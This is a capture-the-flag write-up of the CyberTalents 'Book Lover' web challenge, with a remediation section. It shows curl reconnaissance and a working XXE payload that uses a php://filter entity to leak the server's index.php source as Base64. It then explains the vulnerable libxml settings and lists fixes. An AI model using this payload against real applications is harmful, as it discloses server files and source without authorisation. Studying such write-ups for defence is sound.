# Book Lover — CyberTalents Web Security Write-up

## Challenge Overview

- **Challenge:** Book Lover
- **Platform:** CyberTalents
- **Category:** Web Security
- **Difficulty:** Hard
- **Objective:** Inspect the XML upload functionality, identify the weakness in XML processing, and retrieve the application source code to locate the challenge flag.

> **Flag:** Intentionally hidden. The value is not included in this write-up or in the helper script output.

## 1. Initial Reconnaissance

I started by checking the challenge page with `curl`.

My first request returned `404 Not Found` because the hostname had been copied incorrectly. After correcting it to the hostname provided by the challenge, the page responded successfully.

```bash
export TARGET="http://cdcamxwl32pue3e6mgjk31eotrvme5l3n1jwfqz6o-web.cybertalentslabs.com"
curl -i "$TARGET/"
```

**Relevant output:**

```http
HTTP/1.1 200 OK
Server: nginx/1.27.1
Content-Type: text/html; charset=UTF-8
```

I saved the homepage and searched for forms, input fields, actions, and scripts:

```bash
curl -s "$TARGET/" -o index.html
grep -nEi 'form|input|action|method|enctype|script|href' index.html
```

The relevant HTML was:

```html
<form action="" method="post" enctype="multipart/form-data">
  <input type="text" name="name" placeholder="Your Name" class="form-control">
  <input type="file" name="books" required="required">
  <p>Only xml files accepted</p>
  <button type="submit">Upload</button>
</form>
```

### Analysis

The form submits a `POST` request to the same page and uses `multipart/form-data` for the upload. It contains two fields:

| Field | Purpose |
|---|---|
| `name` | Visitor's name |
| `books` | Uploaded XML document |

This identified the XML upload handler as the main area to investigate.

## 2. Creating Test XML Files

I created one well-formed XML document and one deliberately incomplete XML document.

### Valid XML

```bash
cat > valid.xml <<'EOF'
<?xml version="1.0"?>
<books>
    <book>
        <title>Test Book</title>
        <author>Test Author</author>
    </book>
</books>
EOF
```

### Invalid XML

```bash
printf '<?xml version="1.0"?><books><book>' > invalid.xml
```

I checked that both files existed:

```bash
ls -lh valid.xml invalid.xml
```

**Output:**

```text
-rw-r--r-- 1 zosar zosar  34 Dec 19 22:31 invalid.xml
-rw-r--r-- 1 zosar zosar 132 Dec 19 22:31 valid.xml
```

## 3. Testing the Invalid XML Upload

I uploaded the incomplete XML document:

```bash
curl -sS -i \
  -F "name=Zosar" \
  -F "books=@invalid.xml;type=text/xml" \
  "$TARGET/" | tee invalid_response.txt
```

**Relevant response:**

```http
HTTP/1.1 200 OK
Server: nginx/1.27.1
Content-Type: text/html; charset=UTF-8
```

```html
<h3>Thanks Zosar for sharing your love</h3>
```

The response did not display an XML parsing error or extracted book content.

### Analysis

The `200 OK` status alone does not prove that malformed XML was parsed successfully. It only shows that the application handled the request and returned its normal page. I used a valid document next to confirm whether XML elements were actually processed.

## 4. Confirming XML Parsing with a Valid Document

I uploaded the well-formed XML document and saved the response:

```bash
curl -sS \
  -F "name=ValidTest" \
  -F "books=@valid.xml;type=text/xml" \
  "$TARGET/" -o valid_response.html

grep -nEi 'thanks|error|warning|book|upload' valid_response.html
```

**Output:**

```text
8:    <title>Book Store</title>
31:          <a class="navbar-brand" href="#">Book Lover</a>
42:        <h1>Book Lover</h1>
45:        <h3>Thanks ValidTest for sharing your love</h3><p><br />
47:        Test Book<br />
54:              <input type="file" name="books" required="required">
56:              <button type="submit">Upload</button>
```

### Analysis

The application returned `Test Book` from the uploaded XML document. This confirms that the server parses the XML and displays text extracted from it. Since user-controlled XML is being parsed, I investigated whether external entities were resolved.

## 5. Testing for XML External Entity (XXE)

I tested an external entity that references PHP's `php://filter` stream. The filter Base64-encodes the target file so that PHP source code is returned as text.

I created the following XML document:

```bash
cat > xxe_index.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE books [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/index.php">
]>
<books>
  <book>
    <title>&xxe;</title>
  </book>
</books>
EOF
```

I submitted it through the upload form:

```bash
curl -sS \
  -F "name=XXETest" \
  -F "books=@xxe_index.xml;type=text/xml" \
  "$TARGET/" -o xxe_response.html
```

Then I searched the response for the greeting and long Base64 values:

```bash
grep -n -A3 -B2 'Thanks' xxe_response.html
grep -oE '[A-Za-z0-9+/]{100,}={0,2}' xxe_response.html | head
```

**Relevant output (shortened):**

```html
<h3>Thanks XXETest for sharing your love</h3>
```

```text
PD9waHAKJGZsYWcgPS... [Base64 content shortened]
```

The response contained a long Base64 value beginning with the encoding of a PHP opening tag. This showed that the external entity was resolved and the referenced file content was returned in the response.

### Analysis

The test succeeded because the XML parser expanded the external entity. The `php://filter` wrapper encoded the PHP source as Base64, allowing the source to be returned as text instead of being interpreted as PHP code.

## 6. Decoding the Retrieved Source Code

I saved the server response as `xxe_response.html`. For repeatable extraction, I created a separate helper script named `decode_source.py`.

The script reads the HTML response, locates a Base64 value that decodes to PHP source, decodes it, and redacts the `$flag` assignment before writing the recovered source to disk.

Run the helper with:

```bash
python3 decode_source.py xxe_response.html
```

By default, it writes the redacted source to `index.php.redacted`. I can inspect the relevant section without exposing the flag:

```bash
sed -n '1,30p' index.php.redacted
```

**Relevant recovered source (flag assignment redacted):**

```php
<?php
$flag = '[REDACTED]';

libxml_disable_entity_loader(false);

if($_FILES){
  $books = $_FILES['books'];
  // print_r($books);exit;
  if($books['type'] != 'text/xml'){
    echo 'Only xml Document Allowed';
    exit;
  }

  //check extention
  $ext = pathinfo($books['name'], PATHINFO_EXTENSION);
  if($ext != 'xml'){
    echo 'Only xml Extention Are Allowed';
    exit;
  }

  $xmlstr = file_get_contents($books['tmp_name']);
  $doc = new DOMDocument();

  $doc->loadXML($xmlstr, LIBXML_NOENT);
  $items = $doc->getElementsByTagName('book');

  $name = $_POST['name'];
  $content = nl2br($doc->textContent);
}
?>
```

### Analysis of the Vulnerable Code

Two lines explain the vulnerability:

```php
libxml_disable_entity_loader(false);
```

This enables external entity loading in the PHP/libxml environment used by the challenge.

```php
$doc->loadXML($xmlstr, LIBXML_NOENT);
```

The `LIBXML_NOENT` option enables entity substitution while loading the XML document. Combined with external entity loading, it allows an uploaded XML document to reference local resources.

The application then reads the parsed document's text content:

```php
$content = nl2br($doc->textContent);
```

That is why the expanded entity content appeared in the HTTP response.

The source code also revealed the upload checks:

- The uploaded MIME type is compared with `text/xml`.
- The filename extension is checked for `.xml`.
- The uploaded file is read with `file_get_contents()`.
- The contents are parsed with `DOMDocument::loadXML()`.

These checks restrict the expected upload format, but they do not prevent XXE. The parser configuration and its handling of external entities are the security issue.

## 7. Vulnerability and Impact

- **Vulnerability:** XML External Entity (XXE) injection.
- **Root cause:** The application parses user-controlled XML while allowing external entity resolution and entity substitution.
- **Demonstrated impact:** An uploaded XML document caused the application to disclose its local `index.php` source. The recovered PHP source contained the challenge flag assignment; its value is intentionally omitted here.

## 8. Remediation

A secure implementation should not resolve external entities from untrusted XML. Recommended defensive measures include:

1. Disable external entity loading and prohibit DTD processing for untrusted XML.
2. Avoid entity-substitution options such as `LIBXML_NOENT` when they are not required.
3. Use a parser configuration that explicitly rejects external resources.
4. Validate the expected XML structure after parsing. MIME type and filename extension checks are not XXE protections.
5. Keep the XML parser and its underlying libraries updated.

## 9. Conclusion

I identified the XML upload endpoint by inspecting the homepage source, confirmed that valid XML content was parsed and displayed, and then tested an external entity reference. The application expanded the entity and returned the Base64-encoded contents of its PHP source file. Decoding that response exposed the vulnerable parser configuration and the flag assignment.

The key lesson is that accepting XML files is not inherently unsafe. However, parsing untrusted XML with external entity resolution enabled can lead to local file disclosure.

---

**Files used in this write-up**

- `index.html` — saved homepage source.
- `valid.xml` — valid XML test document.
- `invalid.xml` — malformed XML test document.
- `invalid_response.txt` — response from the malformed XML upload.
- `valid_response.html` — response from the valid XML upload.
- `xxe_index.xml` — XXE test document.
- `xxe_response.html` — response containing the Base64-encoded source.
- `decode_source.py` — separate helper to decode the response while redacting the flag assignment.

**Note:** The `.txt` extension test was discussed but no result was provided, so it is not presented as a completed test.
